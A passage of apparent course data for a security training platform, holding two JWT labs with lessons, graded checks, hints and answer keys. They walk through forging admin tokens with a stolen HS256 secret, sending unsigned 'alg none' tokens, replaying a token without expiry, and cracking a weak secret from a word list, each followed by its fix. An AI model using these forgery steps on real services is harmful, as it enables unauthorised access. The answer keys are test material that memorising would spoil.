again, and store the new one in <code>T</code>."},{k:"if",cond:"handLike(/^GET \\/ships [\\s\\S]*=>\\nHTTP\\/\\S+ 401/)",html:"The token did not arrive. Look at it with <code>echo $T</code>."},{k:"prog",name:"curl"}],hints:["<code>T=$(...)</code> stores what a command prints. The command stands in the lesson, under &quot;Three parts&quot;.","Then <code>curl -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/ships</code>. Double quotes, so that bash replaces <code>$T</code>.","If <code>echo $T</code> prints a text that begins with <code>eyJ</code>, the first step was right."],learnHtml:"From now on, the token is your ticket. Nobody wants to type 300 letters, so put it into a variable. The program <code>grep</code> finds the line, <code>cut</code> takes the text between the quotes.",answer:{cmds:[`T=$(curl -s --json '{"user":"mary","password":"Lantern-Quay-7"}' https://fleet.harbourline.lab/login | grep access_token | cut -d'"' -f4)`,'curl -H "Authorization: Bearer $T" https://fleet.harbourline.lab/ships']},titleHtml:"Keep the token in the variable <code>T</code>, and ask for <code>/ships</code> with it",detailHtml:"The header is <code>Authorization: Bearer</code>, and then the token"},{id:"parts",title:"Look at the token: `echo $T`. Dots cut it into pieces. How many pieces are there?",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"Three parts",id:"s-three-parts"},near:[{k:"ans",v:"2",html:"There are two dots. How many pieces do they make?"}],hints:["<code>echo $T</code>","Look for the dots.","Two dots make <strong>3</strong> pieces: header, payload and signature."],learnHtml:"Look at the long text. It is not one piece. Two signs in it are no letters and no digits, and they cut it.",answer:{v:"3"},titleHtml:"Look at the token: <code>echo $T</code>. Dots cut it into pieces. How many pieces are there?"},{id:"alg",title:"Decode the **first** piece by hand, with `cut` and `base64 -d`. Which method signs this token?",type:"answer_submitted",prompt:"Value of alg",accept:["HS256"],see:{t:"Three parts",id:"s-three-parts"},near:[{k:"ans",v:"jwt",html:"This is the type, <code>typ</code>. The method stands at <code>alg</code>."},{k:"ans",v:"base64",html:"That is only the way of writing. Read the value of <code>alg</code>."}],hints:["<code>echo $T | cut -d. -f1</code>","Behind it: <code>| base64 -d</code>","It says <code>&quot;alg&quot;:&quot;HS256&quot;</code>. The method is <strong>HS256</strong>."],learnHtml:"The first piece says how the token was made. <code>cut -d.</code> cuts at the dots, <code>-f1</code> takes the first piece, <code>base64 -d</code> decodes it. You need no key for this.",answer:{v:"HS256"},titleHtml:"Decode the <strong>first</strong> piece by hand, with <code>cut</code> and <code>base64 -d</code>. Which method signs this token?"},{id:"role",title:"Now the **second** piece. Which `role` does Mary have?",type:"answer_submitted",prompt:"Role",accept:["staff"],see:{t:"Three parts",id:"s-three-parts"},near:[{k:"ans",v:"mary",html:"This is the subject, <code>sub</code>. What stands at <code>role</code>?"},{k:"ans",v:"admin",html:"Not yet! Read the claim <code>role</code>."}],hints:["The same as before, with <code>-f2</code>.","<code>echo $T | cut -d. -f2 | tr &#39;_-&#39; &#39;/+&#39; | base64 -d</code>","You see <code>&quot;role&quot;:&quot;staff&quot;</code>. The role is <strong>staff</strong>."],learnHtml:"The second piece is the interesting one: the claims. Two signs of this alphabet are different from normal Base64, so <code>tr</code> changes them back first.",answer:{v:"staff"},titleHtml:"Now the <strong>second</strong> piece. Which <code>role</code> does Mary have?"},{id:"minutes",title:"`iat` is the moment of birth, `exp` the end, both in seconds since 1970. How many **minutes** does this token live?",type:"answer_submitted",prompt:"Minutes",accept:["15","15 minutes","fifteen"],see:{t:"The claims",id:"s-the-claims"},near:[{k:"ans",v:"900",html:"These are the seconds. Divide by 60."},{k:"ans",v:"0.25",html:"That are the hours. The question is about minutes."}],hints:["<code>jwt decode $T</code> prints the claims in lines. Take <code>exp</code> and <code>iat</code>.","Subtract, and divide by 60. <code>echo $(( (EXP - IAT) / 60 ))</code>, with the numbers.","900 seconds are <strong>15</strong> minutes."],learnHtml:"Two numbers in the claims are very large. They are times, counted in seconds since 1970. Their difference is the life of the token.",answer:{v:"15"},titleHtml:"<code>iat</code> is the moment of birth, <code>exp</code> the end, both in seconds since 1970. How many <strong>minutes</strong> does this token live?"},{id:"lens",title:"By hand is good for understanding, a tool is good for every day. Open the **Token Lens**, and paste your token there",type:"simulated_state",condition:"tokens.sub == mary",see:{t:"Tools",id:"s-tools"},near:[{k:"if",cond:"tokens.state == broken",html:"There is something missing or too much. A token has three parts and two dots. Copy the whole line."},{k:"if",cond:"app(tokens)",html:"Paste the whole token into the field <code>Encoded</code>."}],hints:["Print the token with <code>echo $T</code>, mark it with the mouse, and copy it.","Open <code>Token Lens</code>, and paste it into the field <code>Encoded</code>.","The payload on the right shows <code>&quot;sub&quot;: &quot;mary&quot;</code>."],learnHtml:"Now with a tool. The Token Lens shows the three parts in three colours, explains the claims, and turns the numbers into dates. It works only on your computer, and nothing is sent away.",answer:{steps:["The payload on the right shows <code>&quot;sub&quot;: &quot;mary&quot;</code>."]},titleHtml:"By hand is good for understanding, a tool is good for every day. Open the <strong>Token Lens</strong>, and paste your token there"},{id:"aud",title:"One claim says **for which service** the token is meant. What is its value?",type:"answer_submitted",prompt:"Value",accept:["fleet"],see:{t:"The claims",id:"s-the-claims"},near:[{k:"ans",v:"aud",html:"This is the name of the claim. What is its value?"},{k:"ans",v:"https://fleet.harbourline.lab",html:"This is <code>iss</code>, who made it. Look at <code>aud</code>."}],hints:["It is called audience.","<code>aud</code>","The value is <strong>fleet</strong>."],learnHtml:"A company has many services. A token for the canteen should not open the gate of the harbour. So one claim names the service that shall accept it. The table in the Token Lens explains each name.",answer:{v:"fleet"},titleHtml:"One claim says <strong>for which service</strong> the token is meant. What is its value?"},{id:"change",title:"Promote yourself: press `Change it in Encode`, write `admin` as the role, and send the new token to `/admin/users`. Read why the server refuses it",type:"simulated_state",condition:"handLike(/^GET \\/admin\\/users [\\s\\S]*\\nauthorization: ?bearer eyJ[\\s\\S]*=>\\nHTTP\\/\\S+ 401[\\s\\S]*signature verification failed/i)",see:{t:"The signature",id:"s-the-signature"},near:[{k:"if",cond:"handLike(/^GET \\/admin\\/users [\\s\\S]*=>\\nHTTP\\/\\S+ 403/)",html:"This was the real token, with the role staff. Send the changed one."},{k:"if",cond:"tokens.made",html:"The new token is ready. Bring it into the terminal, and send it to <code>/admin/users</code>."},{k:"prog",name:"curl"}],hints:["In the Token Lens, <code>Change it in Encode</code>. Change <code>&quot;staff&quot;</code> into <code>&quot;admin&quot;</code> in the payload.","Press <code>Type T=... in the terminal</code>, and then Enter in the terminal.","<code>curl -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/admin/users</code>. The server says: signature verification failed."],learnHtml:"You can read everything. Can you also change it? The Token Lens lets you write any claims you like. What it cannot do is make the right signature, because it does not know the secret.",answer:{steps:["<code>curl -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/admin/users</code>.","The server says: signature verification failed."]},titleHtml:"Promote yourself: press <code>Change it in Encode</code>, write <code>admin</code> as the role, and send the new token to <code>/admin/users</code>. Read why the server refuses it"},{id:"secret",title:"The server can check the signature, because it knows a secret: `JWT_SECRET` in `/srv/fleet/settings.py`. Use it to check the token of Mary yourself, in the Token Lens or with `jwt decode --secret`",type:"simulated_state",condition:"tokens.state == verified || typed(/^jwt decode .*(-S|--secret)/)",see:{t:"The signature",id:"s-the-signature"},near:[{k:"cmd",re:"^jwt decode [^-]*$",fl:"",html:"Without <code>--secret</code>, it shows the claims, but it does not check anything."},{k:"if",cond:"tokens.state == invalid",html:"The signature does not fit. Is this the real token of Mary, or the one that you have changed?"},{k:"prog",name:"jwt"}],hints:["<code>grep SECRET /srv/fleet/settings.py</code>","Sign in again first, so that <code>$T</code> is the real token of Mary: press the arrow key up until you find the line with <code>T=$(curl</code>.","<code>jwt decode --secret $S $T</code>, with <code>S=$(grep JWT_SECRET /srv/fleet/settings.py | cut -d&#39;&quot;&#39; -f2)</code>. If the signature is good, you see the claims."],learnHtml:"The server does the same calculation again, with its secret, and compares. If you know the secret, you can do it, too. On this server you are the administrator, so you may look. In a real company, very few people may.",answer:{cmds:[`T=$(curl -s --json '{"user":"mary","password":"Lantern-Quay-7"}' https://fleet.harbourline.lab/login | grep access_token | cut -d'"' -f4)`,`S=$(grep JWT_SECRET /srv/fleet/settings.py | cut -d'"' -f2)`,"jwt decode --secret $S $T"]},titleHtml:"The server can check the signature, because it knows a secret: <code>JWT_SECRET</code> in <code>/srv/fleet/settings.py</code>. Use it to check the token of Mary yourself, in the Token Lens or with <code>jwt decode --secret</code>"},{id:"forge",title:"Whoever has this secret can write any token. Prove it: make a token with the role `admin`, sign it with the secret, and open `/admin/users`",type:"simulated_state",condition:"handLike(/^GET \\/admin\\/users [\\s\\S]*=>\\nHTTP\\/\\S+ 200/)",see:{t:"The signature",id:"s-the-signature"},near:[{k:"if",cond:"handLike(/^GET \\/admin\\/users [\\s\\S]*claim aud is missing/)",html:"The token needs the audience: <code>-a fleet</code>."},{k:"if",cond:"handLike(/^GET \\/admin\\/users [\\s\\S]*claim exp is missing/)",html:"The token needs an end: <code>-e=+15m</code>."},{k:"if",cond:"handLike(/^GET \\/admin\\/users [\\s\\S]*signature verification failed/)",html:"The secret is not right. Look at it with <code>echo $S</code>."},{k:"prog",name:"jwt"}],hints:["<code>jwt encode --secret $S</code>, and then the claims: <code>-P sub=mary -P role=admin</code>, <code>-a fleet</code> for the audience, <code>-e=+15m</code> for the end.","<code>F=$(jwt encode --secret $S -P sub=mary -P role=admin -a fleet -e=+15m)</code>","Then <code>curl -H &quot;Authorization: Bearer $F&quot; https://fleet.harbourline.lab/admin/users</code>"],learnHtml:"This is the most important sentence of the lab: the secret makes the tokens. Whoever gets it does not need any password. He writes himself a token for every user, with every role, and the server cannot see a difference.",answer:{cmds:["F=$(jwt encode --secret $S -P sub=mary -P role=admin -a fleet -e=+15m)",'curl -H "Authorization: Bearer $F" https://fleet.harbourline.lab/admin/users']},titleHtml:"Whoever has this secret can write any token. Prove it: make a token with the role <code>admin</code>, sign it with the secret, and open <code>/admin/users</code>"},{id:"old",title:"Move the clock with `labclock +20m`, and use the token `T` again. Which value has `error` in the header `WWW-Authenticate`?",type:"answer_submitted",prompt:"Value",accept:["invalid_token"],see:{t:"When the token is refused",id:"s-when-the-token-is-refused"},near:[{k:"ans",v:"token has expired",html:"This is the description. What stands behind <code>error=</code>?"},{k:"ans",v:"401",html:"This is the status. Look into the header <code>www-authenticate</code>."}],hints:["<code>labclock +20m</code>","<code>curl -i -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/ships</code>. The option <code>-i</code> shows the headers.","Behind <code>error=</code> stands <strong>invalid_token</strong>, and then the reason: token has expired."],learnHtml:"The claims also hold the end. The server looks at its clock, and that is all. It does not have to store or delete anything. Do not wait for a quarter of an hour, move the clock of the lab.",answer:{v:"invalid_token"},titleHtml:"Move the clock with <code>labclock +20m</code>, and use the token <code>T</code> again. Which value has <code>error</code> in the header <code>WWW-Authenticate</code>?"}],flags:[],quiz:[{id:"q1",prompt:"Who can read the claims of a signed JWT?",options:["Nobody, because it is a hash","Only the user to whom it belongs","Only the server with the secret","Everybody who has the token"],correct:3,explanation:"Base64url is only a way of writing. A signed token is a postcard with a stamp, not a closed letter. So no secrets belong into it.",promptHtml:"Who can read the claims of a signed JWT?",optionsHtml:["Nobody, because it is a hash","Only the user to whom it belongs","Only the server with the secret","Everybody who has the token"],explHtml:"Base64url is only a way of writing. A signed token is a postcard with a stamp, not a closed letter. So no secrets belong into it."},{id:"q2",prompt:"What does the signature prove?",options:["That nobody has copied the token","That the token was sent by its owner, and not by a thief","That the claims are true","That nobody changed the claims later"],correct:3,explanation:"The signature fits only to exactly this header and these claims. It says nothing about who is sending the token now. A copy is as good as the original.",promptHtml:"What does the signature prove?",optionsHtml:["That nobody has copied the token","That the token was sent by its owner, and not by a thief","That the claims are true","That nobody changed the claims later"],explHtml:"The signature fits only to exactly this header and these claims. It says nothing about who is sending the token now. A copy is as good as the original."},{id:"q3",prompt:"Why is it called a **bearer** token?",options:["Because it was invented by a company of this name","Because it carries many claims","Because the person who bears it needs a second password","Because whoever holds it may use it"],correct:3,explanation:"Like cash or a cinema ticket. The server does not ask how you got it. So it needs the same protection as a password.",promptHtml:"Why is it called a <strong>bearer</strong> token?",optionsHtml:["Because it was invented by a company of this name","Because it carries many claims","Because the person who bears it needs a second password","Because whoever holds it may use it"],explHtml:"Like cash or a cinema ticket. The server does not ask how you got it. So it needs the same protection as a password."},{id:"q4",prompt:"With HS256, two services share one secret. One of them only has to **check** tokens. What is the problem?",options:["Checking takes too long","The secret has to be public","It can also make tokens","The tokens become longer"],correct:2,explanation:"HS256 uses the same key for signing and checking. With RS256 or ES256 there are two keys: the private one signs, the public one can only check.",promptHtml:"With HS256, two services share one secret. One of them only has to <strong>check</strong> tokens. What is the problem?",optionsHtml:["Checking takes too long","The secret has to be public","It can also make tokens","The tokens become longer"],explHtml:"HS256 uses the same key for signing and checking. With RS256 or ES256 there are two keys: the private one signs, the public one can only check."},{id:"q5",prompt:"Compare a session with a JWT. What is an advantage of the JWT?",options:["The server can check it without looking anything up","It cannot be stolen","It is shorter than a session id","The server can end it at any moment"],correct:0,explanation:"All data is in the token, and the signature proves it. This is good for many servers. The price: it is hard to take back. A later lab is about this.",promptHtml:"Compare a session with a JWT. What is an advantage of the JWT?",optionsHtml:["The server can check it without looking anything up","It cannot be stolen","It is shorter than a session id","The server can end it at any moment"],explHtml:"All data is in the token, and the signature proves it. This is good for many servers. The price: it is hard to take back. A later lab is about this."}],groups:[{title:"Get it and use it",checks:["login","use"]},{title:"Take it apart",checks:["parts","alg","role","minutes","lens","aud"]},{title:"The signature",checks:["change","secret","forge","old"]}],walk:`<ol>
<li><code>curl --json &#39;{&quot;user&quot;:&quot;mary&quot;,&quot;password&quot;:&quot;Lantern-Quay-7&quot;}&#39; https://fleet.harbourline.lab/login</code></li>
<li>The first line of &quot;By hand in the terminal&quot;, then <code>curl -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/ships</code></li>
<li><code>echo $T</code></li>
<li><code>echo $T | cut -d. -f1 | base64 -d</code></li>
<li><code>echo $T | cut -d. -f2 | tr &#39;_-&#39; &#39;/+&#39; | base64 -d</code></li>
<li>Subtract <code>iat</code> from <code>exp</code>, and divide by 60.</li>
<li>Open the Token Lens. Copy the token out of the terminal, and paste it.</li>
<li>Read the table of the claims.</li>
<li><code>Change it in Encode</code>, change the role, <code>Type T=... in the terminal</code>. Then <code>curl -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/admin/users</code></li>
<li><code>grep SECRET /srv/fleet/settings.py</code>. Then sign in again, and <code>jwt decode --secret THE_SECRET $T</code></li>
<li><code>F=$(jwt encode --secret THE_SECRET -P sub=mary -P role=admin -a fleet -e=+15m)</code>, then <code>/admin/users</code> with <code>$F</code>.</li>
<li><code>labclock +20m</code>, then <code>curl -i -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/ships</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What a bearer token is, and how a program sends it</li>
<li>What the three parts of a JWT are, and how to decode them by hand</li>
<li>What the most important claims mean</li>
<li>What a signature proves, and what it does not hide</li>
</ul>
<h2 id="s-a-token-instead-of-a-cookie">A token instead of a cookie</h2>
<p>A cookie is a good thing for a browser. But an app on a phone, a script or another server has no cookie jar. They use a <strong>token</strong>: a text that proves that you may do something. The program gets it once, and shows it with every request:</p>
<pre><code>GET /ships HTTP/2
Host: fleet.harbourline.lab
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOi...
</code></pre>
<p><strong>Bearer</strong> means: the one who carries it. The server does not ask how you got it. Like a banknote, it works for everybody who holds it. So a token travels only over https, and it does not belong into addresses, logs, screenshots or support tickets.</p>
<p>There are two families:</p>
<div class="md-t"><table>
<thead>
<tr>
<th></th>
<th>Opaque token</th>
<th>JWT</th>
</tr>
</thead>
<tbody><tr>
<td>Looks like</td>
<td><code>tok-8f1c09e2...</code>, a random text</td>
<td>Three parts with dots, begins with <code>eyJ</code></td>
</tr>
<tr>
<td>Where is the data?</td>
<td>On the server</td>
<td>In the token itself</td>
</tr>
<tr>
<td>How is it checked?</td>
<td>The server looks it up</td>
<td>The server checks the signature</td>
</tr>
<tr>
<td>Can it be ended early?</td>
<td>Yes, at once</td>
<td>Only with extra work</td>
</tr>
</tbody></table></div>
<p>The opaque token is the same idea as a session id. The JWT is new.</p>
<h2 id="s-three-parts">Three parts</h2>
<p><strong>JWT</strong> stands for <em>JSON Web Token</em>. The standard, RFC 7519, says that you may pronounce it like the English word &quot;jot&quot;.</p>
<pre><code>eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9 . eyJzdWIiOiJtYXJ5Iiwicm9sZSI6InN0YWZmIn0 . 5rT0...
           header                                    payload                       signature
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Holds</th>
<th>Decoded</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Header</strong></td>
<td>How it is signed</td>
<td><code>{&quot;alg&quot;:&quot;HS256&quot;,&quot;typ&quot;:&quot;JWT&quot;}</code></td>
</tr>
<tr>
<td><strong>Payload</strong></td>
<td>The <strong>claims</strong>: what the token says</td>
<td><code>{&quot;sub&quot;:&quot;mary&quot;,&quot;role&quot;:&quot;staff&quot;,...}</code></td>
</tr>
<tr>
<td><strong>Signature</strong></td>
<td>The proof</td>
<td>Bytes, no text</td>
</tr>
</tbody></table></div>
<p>The first two parts are JSON, written in <strong>base64url</strong>. This is normal Base64 with two other signs, so that it fits into an address: <code>-</code> instead of <code>+</code>, and <code>_</code> instead of <code>/</code>. The <code>=</code> at the end is left out. Every JSON object begins with <code>{&quot;</code>, and in Base64 this becomes <code>eyJ</code>. So you recognise a JWT at once.</p>
<p>By hand in the terminal:</p>
<pre><code>T=$(curl -s --json &#39;{&quot;user&quot;:&quot;mary&quot;,&quot;password&quot;:&quot;Lantern-Quay-7&quot;}&#39; https://fleet.harbourline.lab/login | grep access_token | cut -d&#39;&quot;&#39; -f4)
echo $T | cut -d. -f1 | base64 -d
echo $T | cut -d. -f2 | tr &#39;_-&#39; &#39;/+&#39; | base64 -d
</code></pre>
<p>The real <code>base64</code> then often complains about <code>invalid input</code>, because the <code>=</code> at the end is missing. The text is still right, and <code>2&gt;/dev/null</code> hides the message. In this lab, the command does not complain.</p>
<p><strong>Decoding is not decrypting.</strong> You needed no key. Whoever finds the token can read everything in it.</p>
<h2 id="s-the-claims">The claims</h2>
<p>Seven names are fixed by the standard. They are short, because the token travels with each request. None of them is required, but a good service demands most of them.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Claim</th>
<th>Name</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>iss</code></td>
<td>Issuer</td>
<td>Who made the token</td>
</tr>
<tr>
<td><code>sub</code></td>
<td>Subject</td>
<td>Whom it is about, mostly the user</td>
</tr>
<tr>
<td><code>aud</code></td>
<td>Audience</td>
<td>For which service it is meant</td>
</tr>
<tr>
<td><code>exp</code></td>
<td>Expiration time</td>
<td>Not valid from this moment on</td>
</tr>
<tr>
<td><code>nbf</code></td>
<td>Not before</td>
<td>Not valid until then</td>
</tr>
<tr>
<td><code>iat</code></td>
<td>Issued at</td>
<td>When it was made</td>
</tr>
<tr>
<td><code>jti</code></td>
<td>JWT ID</td>
<td>The number of this one token</td>
</tr>
</tbody></table></div>
<p>All times are seconds since 1 January 1970, UTC. <code>date -d @1794996846</code> turns such a number into a date. Other claims, such as <code>role</code>, are free. Do not put a password, an address or a date of birth into them.</p>
<h2 id="s-the-signature">The signature</h2>
<p>The server calculates the signature like this (HS256):</p>
<pre><code>HMAC-SHA256( header + &quot;.&quot; + payload , secret )
</code></pre>
<p>If one letter of the payload changes, the result is a completely different one. Only somebody with the secret can calculate a new one that fits. So the server believes the claims without looking anything up. You learn more about HMAC in the module &quot;Cryptography&quot;.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Name in <code>alg</code></th>
<th>Keys</th>
<th>Who can check?</th>
</tr>
</thead>
<tbody><tr>
<td><code>HS256</code></td>
<td>One secret for both</td>
<td>Only those who could also sign</td>
</tr>
<tr>
<td><code>RS256</code>, <code>PS256</code></td>
<td>RSA: private and public key</td>
<td>Everybody with the public key</td>
</tr>
<tr>
<td><code>ES256</code></td>
<td>Elliptic curve: private and public key</td>
<td>The same, with shorter signatures</td>
</tr>
</tbody></table></div>
<p>If only one service makes and checks the tokens, <code>HS256</code> is fine. If many services check the tokens of one sign-in server, take a method with two keys.</p>
<p>What the signature does <strong>not</strong> prove: that the sender is the owner, that the claims are still true, and that nobody has a copy.</p>
<h2 id="s-tools">Tools</h2>
<ul>
<li><strong><code>jwt</code></strong> in the terminal: <code>jwt decode $T</code> shows header and claims. <code>--date</code> shows the times as dates. <code>--secret TEXT</code> checks the signature. <code>jwt encode --secret TEXT -P sub=mary -P role=staff -e=+15m</code> makes a token. This is the program jwt-cli. It is not installed on every computer.</li>
<li><strong>Token Lens</strong>: paste a token, and see the parts in colours. In <code>Encode</code> you make one.</li>
</ul>
<p>There are websites that do the same. Never paste a real token there: you would give away your key.</p>
<h2 id="s-when-the-token-is-refused">When the token is refused</h2>
<p>RFC 6750 describes the answer:</p>
<pre><code>HTTP/2 401
www-authenticate: Bearer realm=&quot;fleet&quot;, error=&quot;invalid_token&quot;, error_description=&quot;token has expired&quot;
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Status</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td>401 without <code>error</code></td>
<td>There was no token</td>
</tr>
<tr>
<td>401, <code>invalid_token</code></td>
<td>Expired, changed, or for somebody else. Get a new one</td>
</tr>
<tr>
<td>403, <code>insufficient_scope</code></td>
<td>The token is good, but you may not do this</td>
</tr>
</tbody></table></div>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.rfc-editor.org/rfc/rfc7519.html" target="_blank" rel="noopener noreferrer">RFC 7519, JSON Web Token</a></li>
<li><a href="https://www.rfc-editor.org/rfc/rfc6750.html" target="_blank" rel="noopener noreferrer">RFC 6750, Bearer Token Usage</a></li>
<li><a href="https://github.com/mike-engel/jwt-cli" target="_blank" rel="noopener noreferrer">jwt-cli, the program behind the command jwt</a></li>
</ul>
`,module:"15-cookies"},{schema_version:1,id:"10-jwt-mistakes",title:"Four mistakes with JWT",summary:"The format is good, but the settings are not. A token without a signature, a secret from a word list, a token without an end, and one from the canteen, they all open the gate of our ships. Try each of them on our own test server, and close it.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["jwt","alg none","weak secret","audience","expiry","logs","hardening"],objectives:["Name the most common mistakes in the check of a JWT","Test a service of your own for them","Set algorithm secret expiry and audience correctly","Find misuse in the logs"],standards:{rfc:["RFC 8725","RFC 7519"],cwe:["CWE-347","CWE-327","CWE-613","CWE-598","CWE-521"],owasp:["A07:2025","A04:2025"],mitre_attack:["T1606"]},lesson:"lesson.md",desktop:{machine:"linux",world:{admin:!0,host:"fleet01",ip:"10.20.4.64"},kits:["web","cookies"],apps:["terminal","tokens","tide","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Paige: Jason is no admin",body:"The API says that Jason opened the list of all users in the night. Jason is a normal member of the staff, and he was asleep. Tyler set up fleet.harbourline.lab in a hurry. Please find out what is wrong with its tokens. This message is your permission for tests on fleet01 and on the canteen service. The sudo password is shellschool. For tests: mary, Lantern-Quay-7.",icon:"tokens"},web:{sites:[{use:"fleet",old:!0,settings:{JWT_SECRET:"anchor",JWT_ALGORITHMS:["HS256","none"],JWT_REQUIRE_EXP:!1,JWT_AUDIENCE:null},show:["JWT_SECRET","JWT_VERIFY_SIGNATURE","JWT_ALGORITHMS","JWT_REQUIRE_EXP","JWT_AUDIENCE","ACCESS_TOKEN_SECONDS"]},"canteen"]},files:[{path:"/home/learner/common-words.txt",age:90,content:`123456
password
qwerty
letmein
secret
admin
welcome
monkey
dragon
sunshine
harbour
harbourline
ship
sailor
anchor
captain
starfish
lighthouse
summer2026
changeme
test
supersecret
your-256-bit-secret
jwtsecret
key
`}]},checks:[{id:"notice",title:"In `/var/log/fleet/app.log`, `admin-list` means: somebody has read the list of all users. Jason is no admin. From which address did it happen?",type:"answer_submitted",prompt:"IP address",accept:["203.0.113.77"],see:{t:"What the log shows",id:"s-what-the-log-shows"},near:[{k:"ans",v:"10.20.4.52",html:"That is Paige, and she may do it. Look at the line with <code>sub=jason</code>."},{k:"ans",v:"10.20.4.70",html:"That is the computer of Jason, by day. Look at the line with <code>admin-list</code>."}],hints:["<code>grep admin-list /var/log/fleet/app.log</code>","Three lines are from the admin Paige or from Jason. Which address stands in the line of Jason?","It is <strong>203.0.113.77</strong>. This is not an address of our company."],learnHtml:"Begin with the complaint. The program writes one line for each important step. You look for a line in which the name and the action do not belong together.",answer:{v:"203.0.113.77"},titleHtml:"In <code>/var/log/fleet/app.log</code>, <code>admin-list</code> means: somebody has read the list of all users. Jason is no admin. From which address did it happen?"},{id:"none",title:"First mistake. In the Token Lens, make a token with the algorithm **none** and the role `admin`. It has no signature at all. Open `/admin/users` with it",type:"simulated_state",condition:"handLike(/^GET \\/admin\\/users [\\s\\S]*\\nauthorization: ?bearer [\\w-]+\\.[\\w-]+\\.\\n[\\s\\S]*=>\\nHTTP\\/\\S+ 200/i)",see:{t:"The algorithm none",id:"s-the-algorithm-none"},near:[{k:"if",cond:"handLike(/^GET \\/admin\\/users [\\s\\S]*bearer [\\w-]+\\.[\\w-]+\\.\\n[\\s\\S]*=>\\nHTTP\\/\\S+ 403/i)",html:"The token was accepted, but the role is not <code>admin</code>. Change the payload."},{k:"if",cond:"handLike(/^GET \\/admin\\/users [\\s\\S]*malformed token/)",html:"A piece is missing. The dot at the end belongs to the token."},{k:"if",cond:"tokens.made",html:"The token is made. Bring it into the terminal, and send it to <code>/admin/users</code>."},{k:"prog",name:"curl"}],hints:["Open the <code>Token Lens</code>, tab <code>Encode</code>. Choose <code>none</code> in the list, and write <code>&quot;role&quot;: &quot;admin&quot;</code> into the payload.","<code>Type T=... in the terminal</code>, then Enter. The token ends with a dot.","<code>curl -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/admin/users</code>"],learnHtml:"You choose the method of the signature yourself, and you choose none. The service reads in your token that nothing has to be checked, and believes it. This is our own test service, and you have permission.",answer:{steps:["<code>curl -H &quot;Authorization: Bearer $T&quot; https://fleet.harbourline.lab/admin/users</code>"]},titleHtml:"First mistake. In the Token Lens, make a token with the algorithm <strong>none</strong> and the role <code>admin</code>. It has no signature at all. Open <code>/admin/users</code> with it"},{id:"algfix",title:"Close it: in `/srv/fleet/settings.py`, allow only `HS256`. Restart the service `fleet`, and send the same token again. Now it is refused",type:"simulated_state",condition:'setting(fleet, JWT_ALGORITHMS == ["HS256"]) && handLike(/algorithm none is not allowed/)',see:{t:"The algorithm none",id:"s-the-algorithm-none"},near:[{k:"if",cond:'setting(fleet, JWT_ALGORITHMS == ["HS256"])',html:"The setting is active. Send the token without a signature once more."},{k:"if",cond:'has(/srv/fleet/settings.py, /^JWT_ALGORITHMS\\s*=\\s*\\["HS256"\\]/m)',html:"The file is right. Restart the service."},{k:"prog",name:"systemctl"}],hints:["The line is <code>JWT_ALGORITHMS</code>. Take <code>&quot;none&quot;</code> out of the list.","<code>JWT_ALGORITHMS = [&quot;HS256&quot;]</code>, then <code>sudo systemctl restart fleet</code>.","Then the same curl command again. The answer is: algorithm none is not allowed."],learnHtml:"Never let the token decide how it is checked. The service gets a list of the methods that it allows. Everything else is thrown away, before anybody looks at the claims.",answer:{cmds:[`sudo sed -i 's/^JWT_ALGORITHMS = \\[[^]]*\\]/JWT_ALGORITHMS = ["HS256"]/' /srv/fleet/settings.py`,"sudo systemctl restart fleet",'curl -s -H "Authorization: Bearer $T" https://fleet.harbourline.lab/admin/users']},titleHtml:"Close it: in <code>/srv/fleet/settings.py</code>, allow only <code>HS256</code>. Restart the service <code>fleet</code>, and send the same token again. Now it is refused"},{id:"eternal",title:"Second mistake. Somebody found a token of Jason in an old support ticket. It is in `~/jason-token.txt`, and it is more than a year old. Ask for `/me` with it",type:"simulated_state",condition:"handLike(/^GET \\/me [\\s\\S]*=>\\nHTTP\\/\\S+ 200[\\s\\S]*for ever/)",see:{t:"A token without an end",id:"s-a-token-without-an-end"},near:[{k:"cmd",re:"-H '[^']*\\$\\(",fl:"",html:"In single quotes, bash does not run <code>$(cat ...)</code>. Use double quotes."},{k:"prog",name:"curl"}],hints:["<code>cat jason-token.txt</code>, and <code>jwt decode --date $(cat jason-token.txt)</code>. Something is missing in the claims.","The token goes into the header, as always: <code>Bearer $(cat jason-token.txt)</code>, in double quotes.","<code>curl -H &quot;Authorization: Bearer $(cat jason-token.txt)&quot; https://fleet.harbourline.lab/me</code>"],learnHtml:"Last year, Jason sent this token to the support, because something did not work. Nobody has thought of it since. Look at its claims first, then use it.",answer:{cmds:["jwt decode --date $(cat jason-token.txt)",'curl -s -H "Authorization: Bearer $(cat jason-token.txt)" https://fleet.harbourline.lab/me']},titleHtml:"Second mistake. Somebody found a token of Jason in an old support ticket. It is in <code>~/jason-token.txt</code>, and it is more than a year old. Ask for <code>/me</code> with it"},{id:"expfix",title:"Close it: tokens without `exp` must be refused. Prove it with the token of Jason",type:"simulated_state",condition:"setting(fleet, JWT_REQUIRE_EXP == True) && handLike(/claim exp is missing/)",see:{t:"A token without an end",id:"s-a-token-without-an-end"},near:[{k:"if",cond:"setting(fleet, JWT_REQUIRE_EXP == True)",html:"The setting is active. Now test it with the old token."},{k:"prog",name:"systemctl"}],hints:["The line is 